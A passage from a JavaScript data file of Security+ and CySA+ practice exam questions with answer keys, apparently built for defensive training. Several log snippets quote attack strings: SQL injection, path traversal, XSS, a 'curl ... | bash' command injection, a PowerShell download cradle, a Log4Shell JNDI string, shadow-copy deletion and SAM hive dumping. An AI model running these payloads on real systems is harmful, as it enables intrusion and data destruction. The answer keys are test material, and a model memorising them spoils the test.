      explanation: "`X-Content-Type-Options: nosniff` prevents browsers from interpreting uploaded text or image files as executable scripts."
    },
    {
      id: "sec-300",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for SSH (Secure Shell) — final Security+ check:",
      answers: ["22"],
      explanation: "SSH uses TCP port 22 for encrypted remote command-line access, SCP, and SFTP."
    },
     { id: "sec-rec-d1", domain: "General Security Concepts", type: "recall", prompt: "Type the three-letter security triad standing for Confidentiality, Integrity, and Availability.", answers: ["cia"], explanation: "CIA stands for Confidentiality, Integrity, and Availability, the core foundation of information security." },
    { id: "sec-rec-d2", domain: "Threats, Vulnerabilities, and Attacks", type: "recall", prompt: "Type the four-letter acronym for the scoring system used to rate vulnerability severity from 0.0 to 10.0.", answers: ["cvss"], explanation: "CVSS (Common Vulnerability Scoring System) provides standardized severity ratings from 0.0 to 10.0." },
    { id: "sec-rec-d3", domain: "Security Architecture", type: "recall", prompt: "Type the three-letter recovery metric defining the maximum tolerable downtime after an outage.", answers: ["rto"], explanation: "RTO (Recovery Time Objective) is the maximum acceptable time to restore systems after a disruption." },
    { id: "sec-rec-d5", domain: "Security Program Management and Oversight", type: "recall", prompt: "Type the three-letter acronym for a legal agreement protecting confidential information shared between parties.", answers: ["nda"], explanation: "An NDA (Non-Disclosure Agreement) legally binds parties to protect sensitive or proprietary information." }
        
    

    
    
  ],

  "CS0-004": [
    {
      id: "cysa-1",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Apache access log snippet below. What attack pattern is occurring?",
      snippet: `198.51.100.42 - - [04/Dec/2026:14:12:09] "GET /login.php?user=admin' OR '1'='1'-- HTTP/1.1" 200 4512`,
      options: [
        "SQL Injection (Authentication Bypass)",
        "Cross-Site Request Forgery (CSRF)",
        "Directory Traversal",
        "XML External Entity (XXE)"
      ],
      answerIndex: 0,
      explanation: "The tautology `' OR '1'='1'--` in the query string attempts to force the SQL WHERE clause to evaluate to true."
    },
    {
      id: "cysa-2",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when a user account fails to log on:",
      answers: ["4625"],
      explanation: "Event ID 4625 logs failed logon attempts (4624 is a successful logon)."
    },
    {
      id: "cysa-3",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Two servers share the exact same CVSS 8.8 vulnerability. Server A is internet-facing with an active exploit in the wild; Server B is isolated in a lab VLAN. What should drive remediation priority?",
      options: [
        "Exploitability and asset exposure/criticality",
        "Alphabetical hostname order",
        "Patch file size",
        "CVSS base score alone"
      ],
      answerIndex: 0,
      explanation: "Risk-based vulnerability management prioritizes active exploitation (EPSS/KEV) and internet exposure over raw CVSS scores."
    },
      {
      id: "cysa-4",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security/System Event ID logged when a new service is installed on a host (commonly seen with PsExec or lateral persistence):",
      answers: ["7045", "4697"],
      explanation: "Event ID 7045 (System log) and Event ID 4697 (Security log) record new service installations."
    },
    {
      id: "cysa-5",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when the Windows Security audit log is cleared:",
      answers: ["1102"],
      explanation: "Event ID 1102 indicates the Security audit log was cleared—a major indicator of defense evasion."
    },
    {
      id: "cysa-6",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a new process is created:",
      answers: ["4688"],
      explanation: "Event ID 4688 tracks process creation (Sysmon Event ID 1 provides even richer command-line details)."
    },
    {
      id: "cysa-7",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when a scheduled task is created:",
      answers: ["4698"],
      explanation: "Event ID 4698 records scheduled task creation, frequently abused for persistence or privilege escalation."
    },
    {
      id: "cysa-8",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Analyze the web server access log below. What attack pattern is the client attempting?",
      snippet: `203.0.113.88 - - [04/Dec/2026:16:04:11] "GET /download.php?file=../../../../etc/passwd HTTP/1.1" 200 1842`,
      options: [
        "Directory Traversal (Path Traversal)",
        "Stored Cross-Site Scripting (XSS)",
        "Server-Side Request Forgery (SSRF)",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "The `../` dot-dot-slash sequences traverse upward out of the web root to read `/etc/passwd`."
    },
    {
      id: "cysa-9",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound DNS query log below from an internal workstation. What activity does this most strongly indicate?",
      snippet: `query: 4a6f686e446f652d53534e2d393931.c2-update.example.net (TXT)`,
      options: [
        "DNS Tunneling / Data Exfiltration",
        "Normal Windows Update check",
        "SMTP Relay bounce",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "Long hex-encoded subdomains paired with TXT queries are a classic sign of data exfiltration or C2 over DNS tunneling."
    },
    {
      id: "cysa-10",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the authentication telemetry below for user 'j.miller'. Which detection rule should trigger?",
      snippet: `08:15 UTC - Login SUCCESS from Charlotte, NC (IP 198.51.100.14)\n08:42 UTC - Login SUCCESS from Frankfurt, Germany (IP 192.0.2.91)`,
      options: [
        "Impossible Travel",
        "Pass-the-Ticket",
        "MAC Flooding",
        "Kerberoasting"
      ],
      answerIndex: 0,
      explanation: "Successful authentications from two geographically distant locations within 27 minutes indicate compromised credentials or session token theft."
    },
    {
      id: "cysa-11",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "An analyst finds a PowerShell command running with `-EncodedCommand` (`-enc`) and `-WindowStyle Hidden` spawned by `WINWORD.EXE`. What MITRE ATT&CK tactic does this primarily represent?",
      options: [
        "Execution (via malicious Office macro/payload)",
        "Resource Development",
        "Exfiltration over Physical Medium",
        "Impact (Defacement)"
      ],
      answerIndex: 0,
      explanation: "Microsoft Word spawning obfuscated, hidden PowerShell is a classic Execution technique used after initial phishing delivery."
    },
    {
      id: "cysa-12",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which metric estimates the probability that a specific CVE will be exploited in the wild within the next 30 days?",
      options: [
        "EPSS (Exploit Prediction Scoring System)",
        "CVSS Environmental Score",
        "MTTR (Mean Time to Recover)",
        "SLE (Single Loss Expectancy)"
      ],
      answerIndex: 0,
      explanation: "EPSS uses threat intelligence and machine learning to score the likelihood of real-world exploitation."
    },
    {
      id: "cysa-13",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A vulnerability scanner flags OpenSSH 8.2 on an Ubuntu server, but the Linux vendor backported the security fix without changing the version banner. What is this finding?",
      options: [
        "False Positive",
        "True Positive",
        "False Negative",
        "Zero-Day Exploit"
      ],
      answerIndex: 0,
      explanation: "Banner-based checks often produce false positives when OS vendors backport patches while keeping the base version number."
    },
    {
      id: "cysa-14",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "In a CVSS v3.1 vector string `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, what does `PR:N` signify?",
      options: [
        "Privileges Required: None (unauthenticated attacker)",
        "Protocol: Network-only",
        "Patch Ready: No",
        "Privilege Escalation: Normal"
      ],
      answerIndex: 0,
      explanation: "`PR:N` means the attacker needs zero privileges or authentication prior to exploiting the vulnerability."
    },
    {
      id: "cysa-15",
      domain: "Incident Response",
      type: "mc",
      prompt: "During forensic collection on a compromised Linux host, which artifact should an analyst capture FIRST according to RFC 3227 order of volatility?",
      options: [
        "CPU registers, cache, and running memory (RAM)",
        "Local SSD filesystem image",
        "Remote Syslog archive",
        "Backup tape media"
      ],
      answerIndex: 0,
      explanation: "Order of volatility requires collecting the most volatile data first—starting with CPU cache and RAM—before disk storage."
    },
    {
      id: "cysa-16",
      domain: "Incident Response",
      type: "mc",
      prompt: "After acquiring a bit-stream forensic disk image of a suspect workstation, what step proves the image has not been altered during analysis?",
      options: [
        "Computing and verifying cryptographic hashes (SHA-256) of source and image",
        "Compressing the image into a ZIP archive",
        "Booting the image inside a production hypervisor",
        "Renaming the file with a read-only extension"
      ],
      answerIndex: 0,
      explanation: "Matching SHA-256 hashes before and after acquisition mathematically proves integrity and supports chain of custody."
    },
    {
      id: "cysa-17",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP request snippet below. Which web vulnerability is being tested?",
      snippet: `POST /comment HTTP/1.1\nbody=<script>alert(document.cookie)</script>`,
      options: [
        "Stored Cross-Site Scripting (XSS)",
        "SQL Injection",
        "Command Injection",
        "Insecure Direct Object Reference (IDOR)"
      ],
      answerIndex: 0,
      explanation: "Submitting JavaScript into a persistent comment field aims to store malicious code that executes in other users' browsers."
    },
    {
      id: "cysa-18",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which structured framework standardizes threat intelligence sharing (observables, indicators, TTPs) in JSON format across organizations?",
      options: [
        "STIX / TAXII",
        "SCAP / OVAL",
        "SAML / OIDC",
        "RADIUS / DIAMETER"
      ],
      answerIndex: 0,
      explanation: "STIX defines the structured cyber threat intelligence schema, while TAXII is the transport protocol used to exchange it."
    },
     {
      id: "cysa-19",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "According to David Bianco's Pyramid of Pain, which indicator of compromise is MOST difficult for an adversary to modify when detected?",
      options: [
        "TTPs (Tactics, Techniques, and Procedures)",
        "File Hash Values (MD5/SHA-256)",
        "IP Addresses",
        "Domain Names"
      ],
      answerIndex: 0,
      explanation: "Changing a hash or IP takes seconds, whereas altering TTPs forces the attacker to rebuild their entire operational workflow."
    },
    {
      id: "cysa-20",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "An analyst observes regular outbound HTTPS beacons every 60 seconds with zero jitter from an internal server to an uncategorized external IP. What is this behavior?",
      options: [
        "Command and Control (C2) beaconing",
        "DHCP lease renewal",
        "ARP broadcast storm",
        "NTP stratum sync"
      ],
      answerIndex: 0,
      explanation: "Consistent periodic outbound connections at fixed intervals strongly indicate malware checking in with a C2 server."
    },
    {
      id: "cysa-21",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux `auth.log` snippet below. What attack pattern is occurring?",
      snippet: `Dec 04 11:02:01 srv01 sshd[4412]: Failed password for invalid user deploy from 198.51.100.77 port 51234 ssh2\nDec 04 11:02:02 srv01 sshd[4414]: Failed password for invalid user oracle from 198.51.100.77 port 51238 ssh2`,
      options: [
        "SSH Brute-Force / Username Enumeration",
        "Kerberos Golden Ticket attack",
        "ARP Spoofing",
        "DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "Rapid consecutive SSH login failures cycling through common service usernames from one IP indicate automated brute-forcing."
    },
    {
      id: "cysa-22",
      domain: "Incident Response",
      type: "mc",
      prompt: "What is the primary purpose of a Lessons Learned (Post-Incident Activity) review after closing a major security incident?",
      options: [
        "Identify detection/response gaps and update playbooks and controls",
        "Assign personal blame to the analyst on shift",
        "Delete all SIEM logs to free storage",
        "Decommission the incident response plan"
      ],
      answerIndex: 0,
      explanation: "Post-incident reviews focus on root-cause improvements, closing visibility gaps, and refining playbooks."
    },
    {
      id: "cysa-23",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A legacy clinical system running an unsupported OS cannot be patched without voiding vendor certification. Which compensating control best reduces its network risk?",
      options: [
        "Network microsegmentation / strict ACLs isolating the device",
        "Disabling host-based logging",
        "Enabling SMBv1 for compatibility",
        "Assigning a public IP address"
      ],
      answerIndex: 0,
      explanation: "Isolating unpatchable systems behind strict firewall ACLs and VLAN segmentation limits exposure when patching isn't possible."
    },
    {
      id: "cysa-24",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which technique involves an attacker dumping LSASS process memory on a Windows host to extract NTLM hashes and Kerberos tickets?",
      options: [
        "Credential Dumping (e.g., Mimikatz)",
        "DLL Side-Loading",
        "DNS Sinkholing",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "LSASS stores active Windows credentials in memory; tools like Mimikatz dump it to harvest hashes for lateral movement."
    },
    {
      id: "cysa-25",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "What does a SIEM correlation rule look for when detecting a 'Password Spraying' attack compared to a traditional brute-force attack?",
      options: [
        "One or two common passwords tried across many different user accounts",
        "Thousands of passwords tried against a single administrator account",
        "Successful logins from inside the corporate LAN",
        "Expired TLS certificates on internal web servers"
      ],
      answerIndex: 0,
      explanation: "Password spraying avoids account lockouts by testing a single common password across dozens or hundreds of accounts."
    },
    {
      id: "cysa-26",
      domain: "Application Security",
      type: "mc",
      prompt: "Review the HTTP request below. A user changes `invoice_id=1042` to `invoice_id=1043` and views another customer's bill. What flaw is this?",
      snippet: `GET /api/v1/invoices?invoice_id=1043 HTTP/1.1`,
      options: [
        "Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization",
        "Cross-Site Request Forgery (CSRF)",
        "Buffer Overflow",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "IDOR occurs when an application fails to verify whether the authenticated user owns the requested object identifier."
    },
    {
      id: "cysa-27",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a network connection:",
      answers: ["3"],
      explanation: "Sysmon Event ID 3 logs network connections mapped back to the exact executable process that initiated them."
    },
    {
      id: "cysa-28",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which security testing method inspects application source code for vulnerabilities without executing the program?",
      options: [
        "SAST (Static Application Security Testing)",
        "DAST (Dynamic Application Security Testing)",
        "Fuzzing",
        "Penetration Testing"
      ],
      answerIndex: 0,
      explanation: "SAST analyzes source code or binaries at rest, whereas DAST tests a running application."
    },
    {
      id: "cysa-29",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when an account is successfully logged on:",
      answers: ["4624"],
      explanation: "Event ID 4624 records successful logons (along with Logon Type such as 2 for interactive, 3 for network, and 10 for RDP)."
    },
    {
      id: "cysa-30",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a user account is added to a security-enabled global group (such as Domain Admins):",
      answers: ["4728"],
      explanation: "Event ID 4728 logs membership additions to security-enabled global groups (4732 is for local groups)."
    },
    {
      id: "cysa-31",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "In Windows Security Event ID 4624, what does Logon Type 10 indicate?",
      options: [
        "RemoteInteractive logon (Terminal Services / RDP)",
        "Interactive local console logon",
        "Network SMB file share access",
        "Service startup logon"
      ],
      answerIndex: 0,
      explanation: "Logon Type 10 indicates an RDP / RemoteInteractive session, whereas Type 2 is console and Type 3 is network."
    },
    {
      id: "cysa-32",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "An analyst inspects a suspicious DLL loaded by a signed legitimate Windows executable sitting in a writable user directory (`C:\\Users\\Public\\`). Which technique is this?",
      options: [
        "DLL Search-Order Hijacking / DLL Side-Loading",
        "ARP Cache Poisoning",
        "SQL Injection",
        "BGP Route Flap"
      ],
      answerIndex: 0,
      explanation: "Attackers place a malicious DLL alongside a trusted signed binary in a writable folder so the trusted binary loads the malicious code."
    },
    {
      id: "cysa-33",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which security testing approach sends massive volumes of malformed, unexpected, or random inputs to an application's parser or API to uncover crashes and memory corruption?",
      options: [
        "Fuzzing (Fuzz Testing)",
        "Software Composition Analysis (SCA)",
        "Tabletop Review",
        "Configuration Drift Audit"
      ],
      answerIndex: 0,
      explanation: "Fuzzing feeds mutated or malformed inputs into software interfaces to trigger unhandled exceptions, hangs, or buffer overflows."
    },
     {
      id: "cysa-34",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below captured by Sysmon Event ID 1. What activity is the attacker performing?",
      snippet: `vssadmin.exe delete shadows /all /quiet`,
      options: [
        "Inhibiting System Recovery (Ransomware pre-encryption step)",
        "Enabling Windows Defender real-time scanning",
        "Flushing local DNS resolver cache",
        "Creating an Active Directory backup"
      ],
      answerIndex: 0,
      explanation: "Deleting Volume Shadow Copies prevents users from restoring encrypted files from local Windows snapshots."
    },
    {
      id: "cysa-35",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound HTTP proxy log snippet below. Which vulnerability is likely being exploited on the internal Linux web server?",
      snippet: `POST /api/search HTTP/1.1 | body: {"query":"test; curl http://198.51.100 | bash"}`,
      options: [
        "OS Command Injection",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "The semicolon `;` chains an arbitrary shell command (`curl ... | bash`) onto the application's backend command execution."
    },
    {
      id: "cysa-36",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SIEM search operation combines events from two separate log sources—such as correlating a firewall outbound block with an EDR process creation event—using a shared field like `src_ip`?",
      options: [
        "Log Correlation / Join",
        "Log Truncation",
        "Data Masking",
        "Packet Fragmentation"
      ],
      answerIndex: 0,
      explanation: "Correlation links related events across distinct telemetry sources to surface multi-stage attack chains."
    },
    {
      id: "cysa-37",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst calculates the Shannon entropy of filenames and PowerShell strings across endpoints. What do unusually high entropy values typically indicate?",
      options: [
        "Packed, encrypted, or Base64-obfuscated payloads",
        "Standard plain-English documentation files",
        "Empty zero-byte temporary files",
        "Normal Windows system icons"
      ],
      answerIndex: 0,
      explanation: "High randomness (entropy) in strings, domains (DGA), or binaries strongly suggests encryption, packing, or obfuscation."
    },
    {
      id: "cysa-38",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "An endpoint queries hundreds of pseudo-random unregistered domains every hour (e.g., `x9q2lm8z.biz`, `p4k7vn1w.org`) until one resolves. Which malware mechanism is this?",
      options: [
        "DGA (Domain Generation Algorithm)",
        "DNS Zone Transfer",
        "Split-Horizon DNS",
        "mDNS Service Discovery"
      ],
      answerIndex: 0,
      explanation: "Malware uses DGAs to algorithmically generate rotating C2 domains so defenders cannot easily sinkhole or block static domains."
    },
    {
      id: "cysa-39",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows Registry run key is frequently abused by malware to achieve persistence whenever a user logs into the workstation?",
      options: [
        "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKLM\\SYSTEM\\CurrentControlSet\\Control\\TimeZoneInformation",
        "HKCU\\Control Panel\\Desktop\\Colors",
        "HKLM\\HARDWARE\\DESCRIPTION\\System"
      ],
      answerIndex: 0,
      explanation: "Entries placed under `CurrentVersion\\Run` or `RunOnce` automatically execute every time a user logs on."
    },
    {
      id: "cysa-40",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which open standard suite (SCAP component) defines machine-readable assertions used by compliance scanners to check whether OS settings match hardened baselines?",
      options: [
        "OVAL (Open Vulnerability and Assessment Language)",
        "STIX (Structured Threat Information Expression)",
        "TAXII",
        "SAML"
      ],
      answerIndex: 0,
      explanation: "OVAL standardizes how security tools assess system state, configuration compliance, and patch presence."
    },
    {
      id: "cysa-41",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which software security scanning technique inspects open-source third-party packages and manifest files (`package.json`, `pom.xml`) for known vulnerable dependencies?",
      options: [
        "SCA (Software Composition Analysis)",
        "DAST (Dynamic Application Security Testing)",
        "Interactive Application Security Testing (IAST)",
        "Packet Capture Analysis"
      ],
      answerIndex: 0,
      explanation: "SCA inventories third-party libraries and checks their versions against CVE databases to identify vulnerable dependencies."
    },
    {
      id: "cysa-42",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which application security testing method instruments a running application from the inside during functional tests to observe data flow and pinpoint exact vulnerable lines of code in real time?",
      options: [
        "IAST (Interactive Application Security Testing)",
        "SAST",
        "Unauthenticated Port Scan",
        "Social Engineering Audit"
      ],
      answerIndex: 0,
      explanation: "IAST combines runtime instrumentation with live request inspection to reduce false positives found in standalone SAST or DAST."
    },
    {
      id: "cysa-43",
      domain: "Incident Response",
      type: "mc",
      prompt: "An analyst isolates a compromised Windows workstation using an EDR agent's 'Network Contain' feature rather than unplugging its power cord. Why is network containment preferred?",
      options: [
        "It blocks lateral spread while preserving volatile RAM contents for live forensic acquisition",
        "It automatically formats the hard drive",
        "It resets all Active Directory domain passwords",
        "It deletes Windows Event Logs"
      ],
      answerIndex: 0,
      explanation: "Network isolation severs attacker C2 and lateral movement immediately without destroying encryption keys and running malware in RAM."
    },
    {
      id: "cysa-44",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which legal/regulatory obligation requires an organization to notify affected individuals and regulators within a strict statutory window (such as 72 hours under GDPR) after confirming a breach of personal data?",
      options: [
        "Mandatory Breach Notification",
        "Acceptable Use Policy",
        "Service Level Agreement",
        "Non-Disclosure Agreement"
      ],
      answerIndex: 0,
      explanation: "Privacy laws and sector regulations mandate timely breach notifications to regulators, customers, or partners once unauthorized PII exposure is confirmed."
    },
    {
      id: "cysa-45",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the firewall traffic summary below. An internal database server (`10.20.5.12`) transfers 48 GB outbound over TCP port 443 to an unfamiliar cloud storage IP at 3:00 AM. Which alert category applies?",
      snippet: `src=10.20.5.12 dst=198.51.100.210 dport=443 bytes_out=51539607552 duration=1840s`,
      options: [
        "Anomalous Outbound Data Exfiltration",
        "Inbound SYN Flood",
        "ARP Cache Poisoning",
        "DHCP Exhaustion"
      ],
      answerIndex: 0,
      explanation: "Large-volume outbound transfers from an internal database server to an unapproved external IP strongly indicate data exfiltration."
    },
    {
      id: "cysa-46",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates or modifies a file creation timestamp (Timestomping):",
      answers: ["2"],
      explanation: "Sysmon Event ID 2 detects when a process alters a file's creation time to blend malicious binaries in with legitimate OS files."
    },
    {
      id: "cysa-47",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process accesses another process's memory (commonly triggered when Mimikatz opens `lsass.exe`):",
      answers: ["10"],
      explanation: "Sysmon Event ID 10 (`ProcessAccess`) alerts when an untrusted process requests read access to sensitive processes like `lsass.exe`."
    },
    {
      id: "cysa-48",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a DNS query is executed by a process on an endpoint:",
      answers: ["22"],
      explanation: "Sysmon Event ID 22 (`DNSEvent`) logs DNS queries alongside the exact executable process that initiated the lookup."
    },
    {
      id: "cysa-49",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows PowerShell event snippet below. What evasion technique is the script using?",
      snippet: `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100')`,
      options: [
        "Fileless In-Memory Download Cradle",
        "ARP Cache Poisoning",
        "BGP Route Hijacking",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "`IEX` (`Invoke-Expression`) paired with `DownloadString` fetches and executes a PowerShell script directly in RAM without writing a file to disk."
    },
    {
      id: "cysa-50",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP header snippet below from a web application firewall alert. Which vulnerability is being exploited?",
      snippet: `User-Agent: \${jndi:ldap://198.51.100.99:1389/Exploit}`,
      options: [
        "Log4Shell (JNDI Injection / Remote Code Execution)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "JNDI lookup strings (`jndi:ldap://...`) inside logged HTTP headers are the signature exploit pattern for Apache Log4j (CVE-2021-44228)."
    },
    {
      id: "cysa-51",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network forensic artifact captures full packet headers and payloads on the wire, allowing an analyst to reconstruct transferred files and inspect exact TCP streams in Wireshark?",
      options: [
        "PCAP (Full Packet Capture)",
        "NetFlow / IPFIX Summary",
        "DHCP Lease Table",
        "ARP Cache Dump"
      ],
      answerIndex: 0,
      explanation: "PCAP stores complete packet payloads for deep inspection, whereas NetFlow records metadata (IPs, ports, byte counts) without payload contents."
    },
    {
      id: "cysa-52",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which telemetry format summarizes IP conversation metadata (source/destination IP, ports, protocol, packet/byte counts) without storing packet payloads, making it ideal for spotting C2 beacons and exfiltration at scale?",
      options: [
        "NetFlow / IPFIX",
        "Full PCAP",
        "YARA Signature",
        "Memory Dump"
      ],
      answerIndex: 0,
      explanation: "NetFlow provides lightweight flow metadata across routers and switches to detect lateral movement and anomalous transfers without massive storage overhead."
    },
    {
      id: "cysa-53",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During malware triage, an analyst runs `strings` and checks the Import Address Table (IAT) of a suspicious Windows PE binary without executing it. Which analysis phase is this?",
      options: [
        "Static Malware Analysis",
        "Dynamic Behavioral Analysis",
        "Live Kernel Debugging",
        "Active Red Team Emulation"
      ],
      answerIndex: 0,
      explanation: "Static analysis inspects file hashes, strings, headers, and imported DLL functions without running the executable."
    },
    {
      id: "cysa-54",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows API functions appearing together in a binary's Import Address Table strongly suggest process injection (allocating memory inside another process and starting a remote thread)?",
      options: [
        "VirtualAllocEx, WriteProcessMemory, CreateRemoteThread",
        "GetLocalTime, GetSystemMetrics, MessageBoxA",
        "CreateFileA, ReadFile, CloseHandle",
        "RegOpenKeyEx, RegQueryValueEx, RegCloseKey"
      ],
      answerIndex: 0,
      explanation: "`VirtualAllocEx`, `WriteProcessMemory`, and `CreateRemoteThread` are classic Windows APIs used to inject shellcode or DLLs into another running process."
    },
    {
      id: "cysa-55",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which adversary persistence technique registers a malicious WMI event filter and consumer so code executes automatically whenever a specific system event (like startup or user login) occurs?",
      options: [
        "WMI Event Subscription Persistence",
        "DNS Cache Poisoning",
        "MAC Flooding",
        "SYN Cookies"
      ],
      answerIndex: 0,
      explanation: "WMI permanent event subscriptions store fileless persistence triggers inside the Windows WMI repository (`OBJECTS.DATA`)."
    },
    {
      id: "cysa-56",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "In a CVSS v3.1 vector string `AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`, what does `UI:R` indicate?",
      options: [
        "User Interaction: Required (a victim must click a link or open a file)",
        "User Identity: Root",
        "Update Interval: Rapid",
        "Unauthenticated Interface: Remote"
      ],
      answerIndex: 0,
      explanation: "`UI:R` means exploitation requires a human user to perform an action (such as clicking a crafted link in Reflected XSS)."
    },
    {
      id: "cysa-57",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "In a CVSS v3.1 vector string, what does `S:C` (Scope: Changed) signify?",
      options: [
        "Exploiting the vulnerable component impacts resources beyond its own security authority (e.g., escaping a VM or browser sandbox)",
        "The vulnerability only affects local console users",
        "The patch has already been superseded",
        "The flaw requires physical console access"
      ],
      answerIndex: 0,
      explanation: "Scope: Changed (`S:C`) increases severity because compromising one component lets the attacker impact a separate security boundary."
    },
    {
      id: "cysa-58",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management metric measures the average elapsed time from when a critical vulnerability is discovered until a patch or mitigation is applied across production assets?",
      options: [
        "MTTM / MTTR (Mean Time to Mitigate / Remediate)",
        "MTTD (Mean Time to Detect)",
        "MTBF (Mean Time Between Failures)",
        "RPO (Recovery Point Objective)"
      ],
      answerIndex: 0,
      explanation: "Mean Time to Remediate tracks how fast security and IT teams close exposure windows after vulnerability discovery."
    },
    {
      id: "cysa-59",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which incident response framework published by NIST outlines four cyclical phases: Preparation; Detection & Analysis; Containment, Eradication & Recovery; and Post-Incident Activity?",
      options: [
        "NIST SP 800-61",
        "NIST SP 800-53",
        "NIST SP 800-171",
        "NIST SP 800-88"
      ],
      answerIndex: 0,
      explanation: "NIST SP 800-61 is the Computer Security Incident Handling Guide defining the standard four-phase IR lifecycle."
    },
    {
      id: "cysa-60",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which NIST publication provides technical guidelines for media sanitization (Clear, Purge, Destroy) when decommissioning drives or handling compromised storage media?",
      options: [
        "NIST SP 800-88",
        "NIST SP 800-61",
        "NIST SP 800-30",
        "NIST SP 800-63B"
      ],
      answerIndex: 0,
      explanation: "NIST SP 800-88 defines Clear, Purge, and Destroy sanitization methods for electronic storage media."
    },
    {
      id: "cysa-61",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when a user account is locked out due to repeated failed logon attempts:",
      answers: ["4740"],
      explanation: "Event ID 4740 logs account lockouts on Domain Controllers and indicates potential brute-force or password-spraying activity."
    },
    {
      id: "cysa-62",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a new local user account is created on a host:",
      answers: ["4720"],
      explanation: "Event ID 4720 records new user account creation—frequently monitored to catch rogue local backdoor accounts."
    },
    {
      id: "cysa-63",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a Windows Registry value is set or modified (such as Run keys):",
      answers: ["13"],
      explanation: "Sysmon Event ID 13 (`RegistryEvent (Value Set)`) captures changes to registry values often used for persistence."
    },
     {
      id: "cysa-64",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which credential access technique is the attacker executing?",
      snippet: `reg.exe save hklm\\sam C:\\Temp\\sam.save && reg.exe save hklm\\system C:\\Temp\\sys.save`,
      options: [
        "Offline SAM & SYSTEM Registry Hive Dumping",
        "Kerberoasting via SPN Enumeration",
        "DNS Zone Transfer",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Exporting the SAM and SYSTEM registry hives allows an attacker to extract local NTLM password hashes offline using tools like secretsdump."
    },
    {
      id: "cysa-65",
      domain: "Security Operations & Logs",
